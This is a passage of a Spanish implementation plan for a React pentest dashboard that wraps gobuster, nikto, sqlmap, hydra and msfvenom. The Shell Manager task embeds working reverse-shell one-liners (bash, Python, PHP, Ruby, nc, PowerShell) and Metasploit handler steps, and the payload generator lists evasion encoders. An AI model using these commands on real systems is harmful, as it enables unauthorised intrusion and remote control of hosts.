            <input value={url} onChange={e => setUrl(e.target.value)}
                   placeholder={activeTarget || "http://target.com"}
                   disabled={running} style={inputStyle} />
          </div>
          <div>
            <div style={labelStyle}>WORDLIST</div>
            <input value={wordlist} onChange={e => setWordlist(e.target.value)}
                   disabled={running} style={inputStyle} />
          </div>
          <div>
            <div style={labelStyle}>EXTENSIONES</div>
            <input value={ext} onChange={e => setExt(e.target.value)}
                   placeholder="php,html,txt,bak" disabled={running} style={inputStyle} />
          </div>
          <div style={{ fontSize: 7, color: "#2a3345", lineHeight: 1.6, marginTop: 4 }}>
            Wordlists disponibles:<br />
            /usr/share/dirb/wordlists/common.txt<br />
            /usr/share/dirb/wordlists/big.txt
          </div>
        </>
      )}
    />
  );
}
```

---

## Task 6: Vuln Scanner UI

**Files:**
- Rewrite: `c:\Users\MattLpzZ\Downloads\REPOSITORIOS\H4CK-OS\netscope\src\pages\VulnScanner.jsx`

- [ ] **Step 1: Reemplazar VulnScanner.jsx**

```jsx
import { useState } from "react";
import { useWorkspace } from "../context/WorkspaceContext.jsx";
import ToolTerminal from "../components/ToolTerminal.jsx";

export default function VulnScanner({ onBack }) {
  const { activeTarget } = useWorkspace();
  const [target, setTarget] = useState("");
  const [port,   setPort]   = useState("80");

  const inputStyle = {
    background: "#0a0e18", border: "1px solid #12182a", borderRadius: 5,
    padding: "6px 10px", color: "#e5e5e7", fontSize: 9,
    fontFamily: "inherit", outline: "none", width: "100%", boxSizing: "border-box",
  };
  const labelStyle = { fontSize: 7, color: "#4a5568", letterSpacing: 1.5, marginBottom: 4 };

  return (
    <ToolTerminal
      toolId="vulnscan"
      title="VULN SCANNER"
      icon="🔬"
      color="#ff9f0a"
      endpoint="/api/tools/vulnscan"
      buildBody={() => {
        const t = target.trim() || activeTarget;
        if (!t) { alert("Introduce un target"); return null; }
        return { target: t, port };
      }}
      renderControls={running => (
        <>
          <div>
            <div style={labelStyle}>TARGET (IP o dominio)</div>
            <input value={target} onChange={e => setTarget(e.target.value)}
                   placeholder={activeTarget || "192.168.1.1"}
                   disabled={running} style={inputStyle} />
          </div>
          <div>
            <div style={labelStyle}>PUERTO</div>
            <input value={port} onChange={e => setPort(e.target.value)}
                   placeholder="80" disabled={running} style={inputStyle} />
          </div>
          <div style={{ fontSize: 7, color: "#2a3345", lineHeight: 1.6 }}>
            Nikto detecta:<br />
            • Versiones de software vulnerables<br />
            • Cabeceras de seguridad ausentes<br />
            • Archivos y directorios peligrosos<br />
            • Configuraciones inseguras del servidor
          </div>
        </>
      )}
    />
  );
}
```

---

## Task 7: SQLi Tester UI

**Files:**
- Rewrite: `c:\Users\MattLpzZ\Downloads\REPOSITORIOS\H4CK-OS\netscope\src\pages\SQLiTester.jsx`

- [ ] **Step 1: Reemplazar SQLiTester.jsx**

```jsx
import { useState } from "react";
import { useWorkspace } from "../context/WorkspaceContext.jsx";
import ToolTerminal from "../components/ToolTerminal.jsx";

export default function SQLiTester({ onBack }) {
  const { activeTarget } = useWorkspace();
  const [url,   setUrl]   = useState("");
  const [data,  setData]  = useState("");
  const [level, setLevel] = useState("1");
  const [risk,  setRisk]  = useState("1");

  const inputStyle = {
    background: "#0a0e18", border: "1px solid #12182a", borderRadius: 5,
    padding: "6px 10px", color: "#e5e5e7", fontSize: 9,
    fontFamily: "inherit", outline: "none", width: "100%", boxSizing: "border-box",
  };
  const labelStyle = { fontSize: 7, color: "#4a5568", letterSpacing: 1.5, marginBottom: 4 };

  return (
    <ToolTerminal
      toolId="sqli"
      title="SQLi TESTER"
      icon="💉"
      color="#bf5af2"
      endpoint="/api/tools/sqli"
      buildBody={() => {
        const target = url.trim() || (activeTarget ? `http://${activeTarget}/` : "");
        if (!target) { alert("Introduce una URL con parámetros"); return null; }
        return { url: target, data, level: parseInt(level), risk: parseInt(risk) };
      }}
      renderControls={running => (
        <>
          <div>
            <div style={labelStyle}>URL (con parámetros ?id=1)</div>
            <input value={url} onChange={e => setUrl(e.target.value)}
                   placeholder="http://target.com/page.php?id=1"
                   disabled={running} style={inputStyle} />
          </div>
          <div>
            <div style={labelStyle}>POST DATA (opcional)</div>
            <input value={data} onChange={e => setData(e.target.value)}
                   placeholder="user=admin&pass=test" disabled={running} style={inputStyle} />
          </div>
          <div style={{ display: "flex", gap: 8 }}>
            <div style={{ flex: 1 }}>
              <div style={labelStyle}>LEVEL (1-5)</div>
              <select value={level} onChange={e => setLevel(e.target.value)} disabled={running}
                      style={{ ...inputStyle }}>
                {[1,2,3,4,5].map(n => <option key={n} value={n}>{n}</option>)}
              </select>
            </div>
            <div style={{ flex: 1 }}>
              <div style={labelStyle}>RISK (1-3)</div>
              <select value={risk} onChange={e => setRisk(e.target.value)} disabled={running}
                      style={{ ...inputStyle }}>
                {[1,2,3].map(n => <option key={n} value={n}>{n}</option>)}
              </select>
            </div>
          </div>
          <div style={{ fontSize: 7, color: "#2a3345", lineHeight: 1.6 }}>
            Level 1-2: tests básicos (recomendado)<br />
            Level 3-5: tests agresivos, más lento<br />
            Risk 1: inyecciones seguras<br />
            Risk 2-3: puede modificar datos
          </div>
        </>
      )}
    />
  );
}
```

---

## Task 8: Brute Force UI

**Files:**
- Rewrite: `c:\Users\MattLpzZ\Downloads\REPOSITORIOS\H4CK-OS\netscope\src\pages\BruteForce.jsx`

- [ ] **Step 1: Reemplazar BruteForce.jsx**

```jsx
import { useState } from "react";
import { useWorkspace } from "../context/WorkspaceContext.jsx";
import ToolTerminal from "../components/ToolTerminal.jsx";

const PROTOCOLS = ["ssh","ftp","telnet","mysql","mssql","rdp","smtp","pop3","imap","http-get"];

export default function BruteForce({ onBack }) {
  const { activeTarget } = useWorkspace();
  const [target,   setTarget]   = useState("");
  const [proto,    setProto]    = useState("ssh");
  const [username, setUsername] = useState("admin");
  const [passwords,setPasswords]= useState("");
  const [port,     setPort]     = useState("");

  const inputStyle = {
    background: "#0a0e18", border: "1px solid #12182a", borderRadius: 5,
    padding: "6px 10px", color: "#e5e5e7", fontSize: 9,
    fontFamily: "inherit", outline: "none", width: "100%", boxSizing: "border-box",
  };
  const labelStyle = { fontSize: 7, color: "#4a5568", letterSpacing: 1.5, marginBottom: 4 };

  return (
    <ToolTerminal
      toolId="bruteforce"
      title="BRUTE FORCE"
      icon="🔑"
      color="#ff6b35"
      endpoint="/api/tools/bruteforce"
      buildBody={() => {
        const t = target.trim() || activeTarget;
        if (!t) { alert("Introduce un target"); return null; }
        return { target: t, protocol: proto, username, passwords, port };
      }}
      renderControls={running => (
        <>
          <div>
            <div style={labelStyle}>TARGET</div>
            <input value={target} onChange={e => setTarget(e.target.value)}
                   placeholder={activeTarget || "192.168.1.1"}
                   disabled={running} style={inputStyle} />
          </div>
          <div style={{ display: "flex", gap: 8 }}>
            <div style={{ flex: 1 }}>
              <div style={labelStyle}>PROTOCOLO</div>
              <select value={proto} onChange={e => setProto(e.target.value)}
                      disabled={running} style={{ ...inputStyle }}>
                {PROTOCOLS.map(p => <option key={p} value={p}>{p.toUpperCase()}</option>)}
              </select>
            </div>
            <div style={{ flex: 1 }}>
              <div style={labelStyle}>PUERTO</div>
              <input value={port} onChange={e => setPort(e.target.value)}
                     placeholder="auto" disabled={running}
                     style={{ ...inputStyle }} />
            </div>
          </div>
          <div>
            <div style={labelStyle}>USUARIO</div>
            <input value={username} onChange={e => setUsername(e.target.value)}
                   disabled={running} style={inputStyle} />
          </div>
          <div>
            <div style={labelStyle}>CONTRASEÑAS (una por línea, vacío = lista común)</div>
            <textarea value={passwords} onChange={e => setPasswords(e.target.value)}
                      rows={4} disabled={running} placeholder={"admin\npassword\n123456\nroot"}
                      style={{ ...inputStyle, resize: "none", lineHeight: 1.5 }} />
          </div>
        </>
      )}
    />
  );
}
```

---

## Task 9: Shell Manager UI

**Files:**
- Rewrite: `c:\Users\MattLpzZ\Downloads\REPOSITORIOS\H4CK-OS\netscope\src\pages\ShellManager.jsx`

- [ ] **Step 1: Reemplazar ShellManager.jsx**

```jsx
import { useState, useEffect } from "react";
import { useWorkspace } from "../context/WorkspaceContext.jsx";

const AI = "http://localhost:7860";

const PORTS = [4444, 4445, 4446];

const SHELL_CMDS = {
  bash:   "bash -i >& /dev/tcp/LHOST/LPORT 0>&1",
  python: "python3 -c \"import socket,subprocess,os;s=socket.socket();s.connect(('LHOST',LPORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(['/bin/bash','-i'])\"",
  php:    "php -r \"$sock=fsockopen('LHOST',LPORT);exec('/bin/bash -i <&3 >&3 2>&3');\"",
  ruby:   "ruby -rsocket -e\"f=TCPSocket.open('LHOST',LPORT).to_i;exec sprintf('/bin/bash -i <&%d >&%d 2>&%d',f,f,f)\"",
  nc:     "nc -e /bin/bash LHOST LPORT",
  powershell: "$client = New-Object System.Net.Sockets.TCPClient('LHOST',LPORT);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()",
};

export default function ShellManager({ onBack }) {
  const { addSession, addEvent } = useWorkspace();
  const [shells,  setShells]  = useState([]);
  const [lhost,   setLhost]   = useState("192.168.1.100");
  const [lport,   setLport]   = useState("4444");
  const [cmdType, setCmdType] = useState("bash");
  const [copied,  setCopied]  = useState("");

  useEffect(() => { fetchShells(); }, []);
  useEffect(() => { const t = setInterval(fetchShells, 5000); return () => clearInterval(t); }, []);

  async function fetchShells() {
    try {
      const r = await fetch(`${AI}/api/shells/list`);
      const d = await r.json();
      setShells(d.shells || []);
    } catch {}
  }

  function copyCmd() {
    const cmd = SHELL_CMDS[cmdType]
      .replace(/LHOST/g, lhost)
      .replace(/LPORT/g, lport);
    navigator.clipboard.writeText(cmd).then(() => {
      setCopied(cmdType);
      addEvent("SHELLS", `Reverse shell copiado: ${cmdType} → ${lhost}:${lport}`, "info");
      setTimeout(() => setCopied(""), 2000);
    });
  }

  const inputStyle = {
    background: "#0a0e18", border: "1px solid #12182a", borderRadius: 5,
    padding: "6px 10px", color: "#e5e5e7", fontSize: 9,
    fontFamily: "inherit", outline: "none",
  };

  return (
    <div style={{ display: "flex", flexDirection: "column", height: "100%",
                  background: "#060810", fontFamily: "'IBM Plex Mono',monospace" }}>

      <div style={{ height: 44, display: "flex", alignItems: "center", gap: 10,
                    padding: "0 16px", borderBottom: "1px solid #0e1424", flexShrink: 0 }}>
        <span style={{ fontSize: 16 }}>🐚</span>
        <span style={{ fontFamily: "'Orbitron',monospace", fontSize: 11, fontWeight: 900,
                        color: "#32d74b", letterSpacing: 3 }}>SHELL MANAGER</span>
        <div style={{ flex: 1 }} />
        <button onClick={fetchShells}
                style={{ background: "transparent", border: "1px solid #12182a",
                         borderRadius: 4, color: "#4a5568", fontSize: 8, padding: "3px 8px", cursor: "pointer" }}>
          ⟳ Refresh
        </button>
      </div>

      <div style={{ flex: 1, display: "flex", overflow: "hidden" }}>

        {/* LEFT — Ports status */}
        <div style={{ width: 280, borderRight: "1px solid #0e1424", padding: 14,
                      display: "flex", flexDirection: "column", gap: 10 }}>
          <div style={{ fontSize: 7, color: "#4a5568", letterSpacing: 2, marginBottom: 4 }}>
            PUERTOS DE ESCUCHA
          </div>
          {shells.map(sh => (
            <div key={sh.port} style={{
              background: sh.status === "active" ? "#32d74b10" : "#0a0e18",
              border: `1px solid ${sh.status === "active" ? "#32d74b44" : "#12182a"}`,
              borderRadius: 6, padding: "10px 12px",
            }}>
              <div style={{ display: "flex", alignItems: "center", gap: 8 }}>
                <span style={{ width: 8, height: 8, borderRadius: "50%",
                               background: sh.status === "active" ? "#32d74b" : "#1a2235",
                               boxShadow: sh.status === "active" ? "0 0 6px #32d74b" : "none" }} />
                <span style={{ fontSize: 11, color: sh.status === "active" ? "#32d74b" : "#4a5568",
                               fontFamily: "'Orbitron',monospace", fontWeight: 700 }}>
                  :{sh.port}
                </span>
                <span style={{ fontSize: 7, color: "#2a3345", marginLeft: "auto" }}>
                  {sh.status.toUpperCase()}
                </span>
              </div>
              {sh.status === "active" && (
                <div style={{ fontSize: 7, color: "#32d74b70", marginTop: 4 }}>
                  Conexión detectada — usa MSF Console: sessions -l
                </div>
              )}
            </div>
          ))}

          <div style={{ borderTop: "1px solid #0e1424", paddingTop: 12, marginTop: 4 }}>
            <div style={{ fontSize: 7, color: "#4a5568", letterSpacing: 2, marginBottom: 8 }}>
              GENERADOR DE REVERSE SHELL
            </div>
            <div style={{ display: "flex", gap: 6, marginBottom: 6 }}>
              <div style={{ flex: 1 }}>
                <div style={{ fontSize: 6, color: "#4a5568", marginBottom: 3 }}>LHOST</div>
                <input value={lhost} onChange={e => setLhost(e.target.value)}
                       style={{ ...inputStyle, width: "100%", boxSizing: "border-box" }} />
              </div>
              <div style={{ width: 70 }}>
                <div style={{ fontSize: 6, color: "#4a5568", marginBottom: 3 }}>LPORT</div>
                <input value={lport} onChange={e => setLport(e.target.value)}
                       style={{ ...inputStyle, width: "100%", boxSizing: "border-box" }} />
              </div>
            </div>
            <div style={{ display: "flex", flexWrap: "wrap", gap: 3, marginBottom: 8 }}>
              {Object.keys(SHELL_CMDS).map(k => (
                <button key={k} onClick={() => setCmdType(k)}
                        style={{
                          background: cmdType === k ? "#32d74b18" : "#0a0e18",
                          border: `1px solid ${cmdType === k ? "#32d74b44" : "#12182a"}`,
                          borderRadius: 4, color: cmdType === k ? "#32d74b" : "#4a5568",
                          fontSize: 7, padding: "2px 7px", cursor: "pointer",
                        }}>{k}</button>
              ))}
            </div>
            <button onClick={copyCmd}
                    style={{
                      width: "100%", padding: "8px",
                      background: copied === cmdType ? "#32d74b18" : "#0a0e18",
                      border: `1px solid ${copied === cmdType ? "#32d74b44" : "#12182a"}`,
                      borderRadius: 5, color: copied === cmdType ? "#32d74b" : "#4a5568",
                      fontSize: 9, cursor: "pointer", fontFamily: "inherit",
                    }}>
              {copied === cmdType ? "✓ COPIADO" : "📋 COPIAR COMANDO"}
            </button>
          </div>
        </div>

        {/* RIGHT — Command preview */}
        <div style={{ flex: 1, padding: 14, overflowY: "auto" }}>
          <div style={{ fontSize: 7, color: "#4a5568", letterSpacing: 2, marginBottom: 8 }}>
            COMANDO — {cmdType.toUpperCase()} REVERSE SHELL
          </div>
          <pre style={{
            background: "#02040a", border: "1px solid #0e1424", borderRadius: 6,
            padding: "12px 14px", fontSize: 8, color: "#32d74b",
            lineHeight: 1.7, whiteSpace: "pre-wrap", wordBreak: "break-all",
            fontFamily: "monospace",
          }}>
            {SHELL_CMDS[cmdType].replace(/LHOST/g, lhost).replace(/LPORT/g, lport)}
          </pre>
          <div style={{ marginTop: 14, fontSize: 7, color: "#2a3345", lineHeight: 2 }}>
            1. Asegúrate de que Metasploit tiene un handler activo:<br />
            <span style={{ color: "#32d74b" }}>
              use exploit/multi/handler<br />
              set PAYLOAD {cmdType === "powershell" ? "windows/x64/shell_reverse_tcp" : "linux/x86/shell_reverse_tcp"}<br />
              set LHOST {lhost}<br />
              set LPORT {lport}<br />
              run -j
            </span><br /><br />
            2. Ejecuta el comando en el sistema target<br />
            3. La sesión aparecerá en Shell Manager y MSF Console
          </div>
        </div>
      </div>
    </div>
  );
}
```

---

## Task 10: Payload Generator UI

**Files:**
- Rewrite: `c:\Users\MattLpzZ\Downloads\REPOSITORIOS\H4CK-OS\netscope\src\pages\PayloadGen.jsx`

- [ ] **Step 1: Reemplazar PayloadGen.jsx**

```jsx
import { useState } from "react";
import { useWorkspace } from "../context/WorkspaceContext.jsx";
import ToolTerminal from "../components/ToolTerminal.jsx";

const PAYLOADS = [
  { label: "Linux x86 Reverse Shell",   value: "linux/x86/shell_reverse_tcp",         fmt: "elf" },
  { label: "Linux x64 Reverse Shell",   value: "linux/x64/shell_reverse_tcp",         fmt: "elf" },
  { label: "Windows x64 Reverse Shell", value: "windows/x64/shell_reverse_tcp",       fmt: "exe" },
  { label: "Windows x64 Meterpreter",   value: "windows/x64/meterpreter/reverse_tcp", fmt: "exe" },
  { label: "Android Meterpreter",       value: "android/meterpreter/reverse_tcp",     fmt: "apk" },
  { label: "PHP Webshell",              value: "php/meterpreter_reverse_tcp",          fmt: "php" },
  { label: "Python Reverse Shell",      value: "python/meterpreter_reverse_tcp",      fmt: "py"  },
  { label: "PowerShell Reverse Shell",  value: "windows/powershell_reverse_tcp",      fmt: "ps1" },
];

const ENCODERS = [
  { label: "Sin encoder",           value: "" },
  { label: "x86/shikata_ga_nai",   value: "x86/shikata_ga_nai" },
  { label: "x64/xor_dynamic",      value: "x64/xor_dynamic" },
  { label: "cmd/powershell_base64", value: "cmd/powershell_base64" },
];

export default function PayloadGen({ onBack }) {
  const { activeTarget } = useWorkspace();
  const [selected,  setSelected]  = useState(0);
  const [lhost,     setLhost]     = useState("192.168.1.100");
  const [lport,     setLport]     = useState("4444");
  const [encoder,   setEncoder]   = useState("");
  const [iterations,setIterations]= useState("1");

  const pl = PAYLOADS[selected];

  const inputStyle = {
    background: "#0a0e18", border: "1px solid #12182a", borderRadius: 5,
    padding: "6px 10px", color: "#e5e5e7", fontSize: 9,
    fontFamily: "inherit", outline: "none", width: "100%", boxSizing: "border-box",
  };
  const labelStyle = { fontSize: 7, color: "#4a5568", letterSpacing: 1.5, marginBottom: 4 };

  const previewCmd = `msfvenom -p ${pl.value} LHOST=${lhost} LPORT=${lport} -f ${pl.fmt}${encoder ? ` -e ${encoder} -i ${iterations}` : ""} -o /tmp/payload.${pl.fmt}`;

  return (
    <ToolTerminal
      toolId="payloadgen"
      title="PAYLOAD GEN"
      icon="⚡"
      color="#ffd60a"
      endpoint="/api/tools/payload"
      buildBody={() => ({
        payload: pl.value,
        lhost, lport,
        fmt: pl.fmt,
        encoder,
        iterations: parseInt(iterations) || 1,
      })}
      renderControls={running => (
        <>
          <div>
            <div style={labelStyle}>PAYLOAD</div>
            <select value={selected} onChange={e => setSelected(Number(e.target.value))}
                    disabled={running} style={{ ...inputStyle }}>
              {PAYLOADS.map((p, i) => <option key={i} value={i}>{p.label}</option>)}
            </select>
          </div>
          <div style={{ display: "flex", gap: 8 }}>
            <div style={{ flex: 2 }}>
              <div style={labelStyle}>LHOST</div>
              <input value={lhost} onChange={e => setLhost(e.target.value)}
                     disabled={running} style={inputStyle} />
            </div>
            <div style={{ flex: 1 }}>
              <div style={labelStyle}>LPORT</div>
              <input value={lport} onChange={e => setLport(e.target.value)}
                     disabled={running} style={inputStyle} />
            </div>
          </div>
          <div>
            <div style={labelStyle}>ENCODER (opcional)</div>
            <select value={encoder} onChange={e => setEncoder(e.target.value)}
                    disabled={running} style={{ ...inputStyle }}>
              {ENCODERS.map(e => <option key={e.value} value={e.value}>{e.label}</option>)}
            </select>
          </div>
          {encoder && (
            <div>
              <div style={labelStyle}>ITERACIONES</div>
              <input value={iterations} onChange={e => setIterations(e.target.value)}
                     type="number" min="1" max="20" disabled={running} style={inputStyle} />
            </div>
          )}
          <div style={{ background: "#02040a", border: "1px solid #0e1424",
                        borderRadius: 5, padding: "8px 10px", marginTop: 4 }}>
            <div style={labelStyle}>COMANDO PREVIEW</div>
            <div style={{ fontSize: 7, color: "#ffd60a", lineHeight: 1.6,
                          wordBreak: "break-all", fontFamily: "monospace" }}>
              {previewCmd}
            </div>
          </div>
        </>
      )}
    />
  );
}
```

---

## Self-Review

### Spec coverage
- ✓ Nav "?" help tooltip por herramienta → Task 1
- ✓ `help` text para los 13 tools → Task 1
- ✓ ToolTerminal genérico reutilizable → Task 2
- ✓ `/api/tools/dirfuzz` (gobuster) → Task 3
- ✓ `/api/tools/vulnscan` (nikto) → Task 3
- ✓ `/api/tools/sqli` (sqlmap) → Task 3
- ✓ `/api/tools/bruteforce` (hydra) → Task 3
- ✓ `/api/tools/payload` (msfvenom) → Task 3
- ✓ `/api/shells/list` → Task 3
- ✓ `/api/msf/exec` + `/api/msf/sessions` + `/api/msf/modules` → Task 3
- ✓ `_sse_exec` helper para subprocess streaming → Task 3
- ✓ MSF Console con Console/Sessions/Modules tabs → Task 4
- ✓ Dir Fuzzer UI (gobuster) → Task 5
- ✓ Vuln Scanner UI (nikto) → Task 6
- ✓ SQLi Tester UI (sqlmap) → Task 7
- ✓ Brute Force UI (hydra) → Task 8
- ✓ Shell Manager UI con reverse shell generator → Task 9
- ✓ Payload Gen UI con preview command → Task 10
- ✓ Todos los tools usan `useWorkspace` para `activeTarget` y `addEvent` → consistent

### Type consistency
- `ToolTerminal` props: `toolId, title, icon, color, endpoint, buildBody, renderControls, onResult` → usado igual en Tasks 5-8 y 10
- `_sse_exec(cmd)` → async generator que yields `sse({type, ...})` → consumido por StreamingResponse en Task 3
- `useWorkspace()` → `{ addEvent, setToolActive, activeTarget }` → importado correctamente en todas las tools
- MSF endpoints retornan JSON (no SSE) → MSFConsole usa `fetch` normal, no SSE → correcto
